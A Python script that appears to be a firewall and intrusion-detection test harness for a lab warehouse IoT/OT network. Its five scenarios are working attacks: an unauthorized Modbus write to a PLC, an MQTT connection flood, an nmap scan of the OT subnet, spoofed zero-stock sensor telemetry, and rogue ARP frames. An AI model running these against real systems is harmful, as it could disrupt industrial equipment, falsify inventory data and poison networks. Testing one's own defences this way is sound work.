#!/usr/bin/env python3
import argparse
import json
import os
import socket
import subprocess
import time
from datetime import datetime, timezone
import paho.mqtt.client as mqtt
from pymodbus.client import ModbusTcpClient

BROKER = os.environ.get("MQTT_BROKER", "10.20.10.20")
PLC_IP = os.environ.get("PLC_IP", "10.20.40.10")


def scenario_a():
    print(f"[Scenario A] Attempting unauthorized Modbus TCP write to PLC {PLC_IP}:502...")
    client = ModbusTcpClient(PLC_IP, port=502, timeout=3)
    if client.connect():
        resp = client.write_register(0, 0)
        print(f"  [!] WARNING: Connection succeeded (Firewall policy FAILED): {resp}")
        client.close()
    else:
        print("  [OK] BLOCKED: Modbus TCP connection from VLAN 30 to VLAN 40 denied by firewall.")


def scenario_b():
    print(f"[Scenario B] Launching MQTT flood toward {BROKER}:1883...")
    for _ in range(120):
        try:
            s = socket.create_connection((BROKER, 1883), timeout=1)
            s.close()
        except OSError:
            pass
    print("  [DONE] Completed 120 rapid TCP/1883 connections.")


def scenario_c():
    print("[Scenario C] Scanning OT subnet 10.20.40.0/24...")
    res = subprocess.run(["nmap", "-Pn", "-p", "22,80,443,502,1883", "--max-retries", "1", "10.20.40.10-12"], capture_output=True, text=True)
    print(res.stdout)


def scenario_d():
    print(f"[Scenario D] Publishing spoofed zero-stock reading to {BROKER}:1883...")
    client = mqtt.Client(mqtt.CallbackAPIVersion.VERSION2, client_id="rogue-spoof-99")
    client.connect(BROKER, 1883, 60)
    client.publish("securechain/acme/warehouse-1/scanner/sensor-wh1-0007/telemetry", json.dumps({
        "device_id": "sensor-wh1-0007", "site_id": "warehouse-1",
        "ts": datetime.now(timezone.utc).isoformat(), "sku": "SKU-1042", "stock_count": 0
    }))
    time.sleep(0.5)
    client.disconnect()
    print("  [DONE] Spoofed stock_count=0 published.")


def scenario_e():
    print("[Scenario E] Sending gratuitous ARP with rogue MAC on VLAN 30...")
    from scapy.all import ARP, Ether, sendp
    pkt = Ether(src="de:ad:be:ef:99:99", dst="ff:ff:ff:ff:ff:ff") / ARP(
        op=2, hwsrc="de:ad:be:ef:99:99", psrc="10.20.30.99", pdst="10.20.30.1"
    )
    sendp(pkt, iface="eth0", count=5, inter=0.5, verbose=False)
    print("  [DONE] Sent 5 rogue ARP frames.")


if __name__ == "__main__":
    parser = argparse.ArgumentParser()
    parser.add_argument("--scenario", required=True, choices=["A", "B", "C", "D", "E"])
    args = parser.parse_args()
    {"A": scenario_a, "B": scenario_b, "C": scenario_c, "D": scenario_d, "E": scenario_e}[args.scenario]()
